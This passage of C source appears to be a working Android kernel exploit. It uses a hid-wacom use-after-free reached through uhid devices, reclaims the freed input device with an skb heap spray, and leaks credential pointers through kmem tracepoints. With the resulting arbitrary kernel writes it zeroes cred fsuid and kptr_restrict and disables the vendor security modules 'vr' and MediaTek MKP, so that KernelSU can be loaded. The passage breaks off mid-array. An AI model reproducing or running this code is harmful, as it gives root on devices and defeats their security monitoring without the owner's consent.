    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

/* Read one MSC_SERIAL value from an open evdev fd (non-blocking). */
static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    int seen = 0;

    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            seen++;
            if (cve_dbg() && seen <= 12)
                fprintf(stderr, "[dbg] ev type=%u code=%u value=%d\n",
                        ev.type, ev.code, ev.value);
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                if (cve_dbg())
                    fprintf(stderr, "[dbg] MSC_SERIAL after %d ev\n", seen);
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    if (cve_dbg())
        fprintf(stderr, "[dbg] MSC_SERIAL timeout, seen=%d errno=%d\n",
                seen, errno);
    return -1;
}

/* Drop queued evdev events, then send a report and read the leaked word. */
static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    int rc;

    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0) {
        if (cve_dbg())
            fprintf(stderr, "[dbg] leak_read input2 failed errno=%d\n",
                    errno);
        return -1;
    }
    if (leak_flush_enabled()) {
        usleep(10000);
        if (uhid_input2(uhidfd, NULL, 0) < 0 && cve_dbg())
            fprintf(stderr, "[dbg] leak_read flush input2 errno=%d\n",
                    errno);
    }
    rc = read_msc_serial(evfd, val, 500);
    if (cve_dbg())
        fprintf(stderr, "[dbg] leak_read rc=%d val=%#x\n", rc,
                rc == 0 ? *val : 0);
    return rc;
}

/* --- UAF trigger devices (T/P pair, same as the PoC) ----------------- */

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static int spray_fd[SPRAY_PAIRS][2];

static int spray_setup(void) {
    int rcv = 1048576;
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    long per_cpu = n / 8;
    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}

/* Free every sprayed skb so the next attempt can reclaim the same slot. */
static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }
    }
}

/* --- anchor setup/leak helpers --------------------------------------- */

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[64];
    size_t rlen;
    char node[32];
};

/* Create an anchor device, wait for its evdev node, probe and drain. */
static int anchor_create(struct anchor *a, unsigned index) {
    char old[MAXEV][16];
    int nold = list_events(old);
    a->rlen = gen_rdesc(index, a->rdesc);
    a->fd = uhid_open();
    if (a->fd < 0)
        return -1;
    if (uhid_create(a->fd, NAME_ANCHOR, NULL, 0x2200 + index, a->rdesc,
                    a->rlen) < 0)
        return -1;
    /* hid-wacom probe + input registration runs asynchronously and can
     * take longer than a second under load. */
    if (find_new_event(old, nold, a->node, sizeof(a->node), 3000) < 0) {
        fprintf(stderr, "[-] no evdev node for anchor index %u\n", index);
        return -1;
    }
    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        perror("open evdev");
        return -1;
    }
    if (!pump_until_start(a->fd, now_ms() + 3000)) {
        fprintf(stderr, "[-] probe did not start (index %u)\n", index);
        return -1;
    }
    pump_drain(a->fd, now_ms() + 500);
    if (cve_dbg()) {
        char nm[128] = { 0 };

        fprintf(stderr, "[dbg] anchor index=%u node=%s uhidfd=%d evfd=%d\n",
                index, a->node, a->fd, a->evfd);
        if (ioctl(a->evfd, EVIOCGNAME(sizeof(nm) - 1), nm) >= 0)
            fprintf(stderr, "[dbg] evdev name=%s\n", nm);
    }
    return 0;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

/* Leak one 32-bit word at index `index` from a fresh anchor. */
static int leak_word(unsigned index, unsigned *val) {
    struct anchor a = { .fd = -1, .evfd = -1 };
    if (anchor_create(&a, index) < 0) {
        anchor_close(&a);
        return -1;
    }
    int rc = leak_read(a.fd, a.evfd, NULL, 1, val);
    anchor_close(&a);
    return rc;
}

/* --- stage 2: cred leak through the kmem tracepoint ------------------ */

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}

/* Read a small tracefs control file (tracing_on, enable, ...). */
static int trace_rd(const char *path, char *buf, size_t len) {
    int fd;
    ssize_t n;

    if (!len)
        return -1;
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, buf, len - 1);
    close(fd);
    if (n < 0)
        return -1;
    buf[n] = 0;
    return (int)n;
}

static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    /* Bounded: a live ring can otherwise be drained forever. */
    size_t total = 0;
    while (total < (16UL << 20)) {
        ssize_t n = read(fd, tmp, sizeof(tmp));
        if (n <= 0)
            break;
        total += (size_t)n;
    }
    close(fd);
}

static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        trace_drain_cpu(c);
}

/* Fire rss_stat so the world-writable trigger enables kmem_cache_alloc. */
static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += TRACE_PAGE_SIZE)
        p[i] = 1;
    munmap(p, n);
}

static int trace_prepare(void) {
    long t0 = now_ms();

    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0) {
        printf("[t] trace_prepare failed %ld ms\n", now_ms() - t0);
        return -1;
    }
    /* kmem:kmalloc carries the lsm_cred_alloc kzalloc (the SELinux blob). */
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "enable_event:kmem:kmalloc\n");
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_kick();
    usleep(30000);
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    printf("[t] trace_prepare %ld ms\n", now_ms() - t0);
    return 0;
}

static unsigned trace_u32(const unsigned char *b, size_t o) {
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long trace_u64(const unsigned char *b, size_t o) {
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

/*
 * Scan the raw per-CPU ring for kmem_cache_alloc records whose common_pid
 * matches and whose bytes_req/call_site identify prepare_creds' cred_jar
 * allocation.  The last such record is the cred the exec committed.
 */
static int g_tr_pidhit, g_tr_reqhit, g_tr_sitehit;
static unsigned long long g_tr_ptrs[8];
static int g_tr_npts;
/* cred -> lsm_cred_alloc blob pairs, in allocation order.  The blob is a
 * kzalloc(24|32) right after the cred_jar alloc in prepare_creds(). */
static unsigned long long g_pair_cred[8], g_pair_blob[8];
static int g_npairs;
static unsigned long long trace_cred_ptr(const unsigned char *b, size_t n,
                                         int pid) {
    unsigned long long last = 0, pending = 0;
    g_tr_pidhit = g_tr_reqhit = g_tr_sitehit = 0;
    g_tr_npts = 0;
    g_npairs = 0;
    for (size_t base = 0; base + TRACE_PAGE_SIZE <= n; base += TRACE_PAGE_SIZE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TRACE_PAGE_SIZE)
            end = base + TRACE_PAGE_SIZE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                g_tr_pidhit++;
                if (req == CRED_REQ)
                    g_tr_reqhit++;
                if ((site & SITE_LOW_MASK) == CRED_SITE_LOW21)
                    g_tr_sitehit++;
                if (req == CRED_REQ &&
                    (site & SITE_LOW_MASK) == CRED_SITE_LOW21) {
                    last = ptr;
                    pending = ptr;
                    int dup = 0;
                    for (int k = 0; k < g_tr_npts; k++)
                        if (g_tr_ptrs[k] == ptr)
                            dup = 1;
                    if (!dup && g_tr_npts < 8)
                        g_tr_ptrs[g_tr_npts++] = ptr;
                } else if (pending &&
                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&
                           (site & SITE_LOW_MASK) == BLOB_SITE_LOW21) {
                    if (g_npairs < 8) {
                        g_pair_cred[g_npairs] = pending;
                        g_pair_blob[g_npairs] = ptr;
                        g_npairs++;
                    }
                    pending = 0;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

/* A trace hit on AVC_SITE_LOW21 gives the freshly allocated avc_node whose
 * avd.allowed can then be patched; the value comes from the profile. */
static unsigned long long trace_avc_ptr(const unsigned char *b, size_t n,
                                        int pid) {
    unsigned long long last = 0;
    for (size_t base = 0; base + TRACE_PAGE_SIZE <= n; base += TRACE_PAGE_SIZE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TRACE_PAGE_SIZE)
            end = base + TRACE_PAGE_SIZE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                unsigned long long site;
                unsigned long long ptr;

                if ((int)trace_u32(b, p + 4) != pid) {
                    if (total < 4)
                        break;
                    o += total;
                    continue;
                }
                site = trace_u64(b, p + 8);
                ptr = trace_u64(b, p + 16);
                if ((site & SITE_LOW_MASK) == AVC_SITE_LOW21)
                    last = ptr;
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

/* The 4th field of the Uid: line in /proc/self/status is the fsuid. */
static unsigned child_fsuid(void) {
    char sb[2048];
    int f = open("/proc/self/status", O_RDONLY);
    unsigned a = 0, b = 0, c = 0, d = 0;

    if (f < 0)
        return 0xffffffffu;
    {
        int n = (int)read(f, sb, sizeof(sb) - 1);

        close(f);
        if (n <= 0)
            return 0xffffffffu;
        sb[n] = 0;
    }
    {
        char *p = strstr(sb, "\nUid:");

        if (!p)
            return 0xffffffffu;
        if (sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u", &a, &b, &c, &d) < 4)
            return 0xffffffffu;
    }
    return d;
}

/* One-letter task state from /proc/<pid>/stat, for the "no reply" case:
 * 'S'/'R' means the child is alive and simply did not answer (pipe or
 * scheduling), 'T' is a SIGSTOP-style freeze, 'D' an uninterruptible
 * stall, 'Z' a zombie the non-blocking waitpid has not reaped yet. */
static char child_state(pid_t pid) {
    char path[64], b[512];
    char *p;
    int f;
    int n;

    snprintf(path, sizeof path, "/proc/%d/stat", (int)pid);
    f = open(path, O_RDONLY);
    if (f < 0)
        return '?';
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return '?';
    b[n] = 0;
    p = strrchr(b, ')');
    if (!p || p[1] != ' ' || !p[2])
        return '?';
    return p[2];
}

static int selinux_enforce_now(void) {
    char b[8];
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/*
 * The reclaimed 2k input_dev carries its own vals pointer in the spray
 * payload, so the pad MUTE report's input_handle_event() performs
 *   dev->vals[dev->num_vals++] = {EV_SW, SW_MUTE_DEVICE, 0}
 * with a fully controlled vals pointer: a fixed 8-byte write at an
 * arbitrary kernel address, with no indirect call (so classic CFI never
 * runs).  The pad descriptor maps the touch switch to TOUCHONOFF, so the
 * stored value is 0 and the word is 05 00 0e 00 00 00 00 00.
 *
 * With syn_zero the sw[] state bit is left clear: the switch event is
 * dropped and input_sync()'s EV_SYN/SYN_REPORT appends input_value(0,0,0)
 * instead -- eight clean zero bytes at the same target.
 */
static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* DEV_SW is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit and sw from the profile).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event/grab stay 0. */
    if (!syn_zero)
        memcpy(buf + DEV_SW, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

/* Is the kernelsu module listed in /proc/modules?  Used to detect a
 * successful late-load without relying on ksud's exit status. */
static int kernel_module_live(void) {
    char b[8192];
    int f = open("/proc/modules", O_RDONLY);
    int n;
    const char *nm = getenv("KO_NAME");
    char pat[64];

    if (!nm || !*nm)
        nm = "kernelsu";
    snprintf(pat, sizeof pat, "%s ", nm);
    if (f < 0)
        return 0;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return 0;
    b[n] = 0;
    return strstr(b, pat) != NULL;
}

static long g_uaf_write_calls, g_uaf_write_ms;

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int fired = 0;
    int rc = -1;
    long t_all;

    if (!spray_buf)
        return -1;
    t_all = now_ms();
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    /* The target device MUST be destroyed here: the whole write goes
     * through the pad's stale wacom_shared pointer into the freed sibling
     * input_dev.  Without this destroy the object is still live, the pad
     * reports into the real device and every wave (and every later
     * cred/vr write) silently does nothing. */
    uhid_destroy(fd_t);
    /* The sibling touch input_dev is released asynchronously on a
     * workqueue, so the 2k slab slot is not free when the destroy write
     * returns.  Allocate in timed waves: whichever moment kfree() lands
     * the object on a CPU freelist, the next wave's first allocation on
     * that CPU reclaims exactly that slot.  A single burst either raced
     * the free (~20% of fires) or left a long window for unrelated
     * allocations to take the slot. */
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    usleep(40000);
    for (int w = 0; w < 5; w++) {
        spray_fire(spray_n, spray_buf);
        if (w < 4)
            usleep(40000);
    }
    fired = 1;

    if (fired) {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        uhid_input_raw(fd_p, rep, sizeof(rep));
        usleep(150000);
        rc = 0;
    }
    /* Tear the pad down while the reclaimed fake input_dev is still
     * allocated: the pad's wacom_shared still references the freed
     * sibling, and both the hid-device release and that reference can
     * be consumed after this call returns.  Releasing the spray first
     * would let a deferred teardown dereference an skb that had already
     * been freed and recycled, causing a delayed kernel panic minutes
     * after the run. */
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
        fd_p = -1;
    }
    usleep(200000);
    spray_drain();
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    {
        long cost = now_ms() - t_all;

        g_uaf_write_calls++;
        g_uaf_write_ms += cost;
        printf("[t] uaf write target=%#llx syn=%d cost=%ld ms\n", target,
               syn_zero, cost);
    }
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

/* Eight clean zero bytes at `target`: the switch event is dropped (its
 * state bit is left clear) and input_sync stores EV_SYN{0,0,0} at
 * vals[0].  Used to zero cred->fsuid/fsgid (CRED_FSUID) so root-owned files
 * pass the DAC owner check without CAP_DAC_OVERRIDE. */
static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

/* The ksu_boot stage runs in the same binary but a different translation
 * unit; these expose the per-profile vr values it needs. */
unsigned long long cve_cfg_vr_detect_off(void) {
    return cfg.vr_detect_off;
}

unsigned long long cve_cfg_vr_cred_off(void) {
    return cfg.vr_cred_off;
}

unsigned long long cve_cfg_module_core_base_off(void) {
    return cfg.module_core_base_off;
}

unsigned long long cve_cfg_kptr_restrict(void) {
    return cfg.kptr_restrict;
}

int cve_patch_sym_lookup(const char *name, unsigned long long *addr) {
    return cve_cfg_lookup_sym(name, addr);
}

int cve_cfg_vendor_guard_present(void) {
    int gate = cfg.kprobe_table && cfg.load_module && cfg.module_notify_list;

    return gate || cfg.hd_store_off != 0;
}

int cve_cfg_hd_sites(struct cve_hd_site *out, int max) {
    int n = 0;

    if (max < 1 || !cfg.hd_store_off)
        return 0;
    out[n].off = cfg.hd_store_off;
    out[n].expect0 = cfg.hd_expect0;
    out[n].expect1 = cfg.hd_expect1;
    n++;
    if (n < max && cfg.hd_off2) {
        out[n].off = cfg.hd_off2;
        out[n].expect0 = cfg.hd_expect20;
        out[n].expect1 = cfg.hd_expect21;
        n++;
    }
    if (n < max && cfg.hd_off3) {
        out[n].off = cfg.hd_off3;
        out[n].expect0 = cfg.hd_expect30;
        out[n].expect1 = cfg.hd_expect31;
        n++;
    }
    return n;
}

const char *cve_cfg_vermagic(void) {
    return cfg.vermagic;
}

/* Read a small integer sysctl.  Returns -1 when it cannot be read. */
static int read_sysctl_int(const char *path) {
    char b[32];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/* Parent->child release flag.  The KSU-stage child cannot create files
 * here (fsuid 0 but uid != 0, and /data/local/tmp is 0771), so the parent
 * pre-creates the inode 0666 and the child only waits for the marker. */
static int cve_flag_set(const char *path) {
    int f = open(path, O_WRONLY | O_TRUNC);

    if (f < 0)
        return -1;
    (void)!write(f, "1", 1);
    close(f);
    return 0;
}

static int cve_flag_wait(const char *path, int ms) {
    int rounds = ms / 50;

    if (rounds < 1)
        rounds = 1;
    for (int i = 0; i < rounds; i++) {
        char b[4] = {0};
        int f = open(path, O_RDONLY);

        if (f >= 0) {
            int n = (int)read(f, b, sizeof b - 1);

            close(f);
            if (n > 0 && b[0] == '1')
                return 0;
        }
        usleep(50000);
    }
    return -1;
}

/* Child->parent marker: the KSU stage logs to this file, which already
 * crosses the domain move, so a token there needs no new IPC. */
static int cve_out_has(const char *path, const char *needle) {
    char b[16384];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return 0;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return 0;
    b[n] = 0;
    return strstr(b, needle) != NULL;
}

/* Parent-side SYN zero of kptr_restrict with readback.  The parent's store
 * is the reliable one on firmware that restores the sysctl during the
 * module-gate step, so the child reports when the gate is clear and the
 * parent repeats the clear right before the KSU stage. */
static int parent_kptr_zero(unsigned long long kptr, long spray_n,
                            long spread_ms) {
    long sn = spray_n < 1024 ? 1024 : spray_n;
    const int max_tries = 10;
    int kr = -1, tries = 0;

    if (!kptr)
        return -1;
    for (;;) {
        kr = direct_uaf_write_syn(kptr, sn, spread_ms);
        spray_drain();
        tries++;
        if (read_sysctl_int("/proc/sys/kernel/kptr_restrict") == 0) {
            static const int gaps[] = { 0, 1, 2, 5, 10 };
            int prev = 0;

            printf("[*] kptr_restrict@%#llx zeroed rc=%d tries=%d t=%ld\n",
                   kptr, kr, tries, now_ms());
            (void)fsync(1);
            /* Sample how fast the sysctl is restored after a store.  +0ms is
             * the readback that just succeeded; later samples show whether
             * the reset is write-triggered or periodic. */
            for (size_t i = 0; i < sizeof gaps / sizeof gaps[0]; i++) {
                int v;

                if (gaps[i] > prev)
                    usleep((useconds_t)(gaps[i] - prev) * 1000);
                prev = gaps[i];
                v = read_sysctl_int("/proc/sys/kernel/kptr_restrict");
                printf("[kptr-probe] +%dms v=%d t=%ld\n", gaps[i], v,
                       now_ms());
            }
            (void)fsync(1);
            return 0;
        }
        if (tries >= max_tries) {
            printf("[-] kptr_restrict@%#llx still set after %d tries (rc=%d)\n",
                   kptr, tries, kr);
            (void)fsync(1);
            return -1;
        }
        printf("[*] kptr_restrict try %d rc=%d, retrying\n", tries, kr);
        (void)fsync(1);
        usleep(200000);
    }
}

/* Resolve one W1c target from the profile's single symbol table.  The
 * address is link-time, so add the leaked KASLR slide. */
static unsigned long long vr_tracepoint_addr(unsigned long long slide) {
    unsigned long long addr = 0;

    if (cfg.vr_tracepoint)
        return cfg.vr_tracepoint + slide;
    /* 5.10 uses __tracepoint_initcall_finish; 5.15 uses
     * __tracepoint_sys_exit, with funcs at +0x40 per profile BTF. */
    if (!strncmp(cfg.release, "5.10.", 5) &&
        cve_patch_sym_lookup("__tracepoint_initcall_finish", &addr) && addr)
        return addr + slide;
    if (cve_patch_sym_lookup("__tracepoint_sys_exit", &addr) && addr)
        return addr + slide;
    return 0;
}

/* Is a `vr` kernel module present?  The module is [permanent] and shows up
 * in /proc/modules as "vr <size> ...".  Scan the whole file: on this phone
 * vr sits past the 8 KB mark, so a single fixed-size read missed it and
 * silently skipped the W1c stage. */
static int vr_module_listed(void) {
    char line[1024];
    FILE *f = fopen("/proc/modules", "re");
    int found = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof line, f)) {
        if (strncmp(line, "vr ", 3) == 0) {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found;
}

/* Level 2.5 (DirtyFrag W1c): zero vr's tracepoint->funcs with the SYN zero
 * word so its probe never fires again.  5.15 uses __tracepoint_sys_exit;
 * 5.10 uses __tracepoint_initcall_finish (selected by the profile).
 * "../docs/vr-ko-对抗方案对比.md" explains the three alternatives. */
static int vr_disarm(unsigned long long slide, long spray_n, long spread_ms) {
    unsigned long long tp, off = cfg.vr_funcs_off;
    int rc;

    if (!off) {
        printf("[*] vr: stage disabled (no vr_funcs_off in profile)\n");
        return 0;
    }
    if (!vr_module_listed()) {
        printf("[*] vr: W1c skipped (vr not loaded yet)\n");
        return 0;
    }
    tp = vr_tracepoint_addr(slide);
    if (!tp) {
        /* W1c is optional hardening next to vrpatch; never block the load. */
        printf("[!] vr: tracepoint unresolved, W1c skipped\n");
        return 0;
    }
    rc = direct_uaf_write_syn(tp + off, spray_n, spread_ms);
    spray_drain();
    if (rc < 0) {
        printf("[-] vr: funcs write failed\n");
        return -1;
    }
    printf("[+] vr: %#llx+%#llx (funcs) zeroed\n", tp, off);
    (void)fsync(1);
    return 0;
}

/* MediaTek MKP (mkp.ko) installs android_vh_* probes on cred/SELinux/
 * module-permission paths and forwards mismatches to the TEE service.  On the
 * 5.10 vendor_boot the module is loaded before vr, with panic_on=0 in the
 * static action table, but the service can enable panic.  Clear the funcs
 * pointer of each hook with the same SYN zero store used for vr.  Missing
 * symbols mean the firmware has no MKP and are skipped. */
static const char *const mkp_hook_names[] = {
    "__tracepoint_android_vh_commit_creds",
    "__tracepoint_android_vh_override_creds",
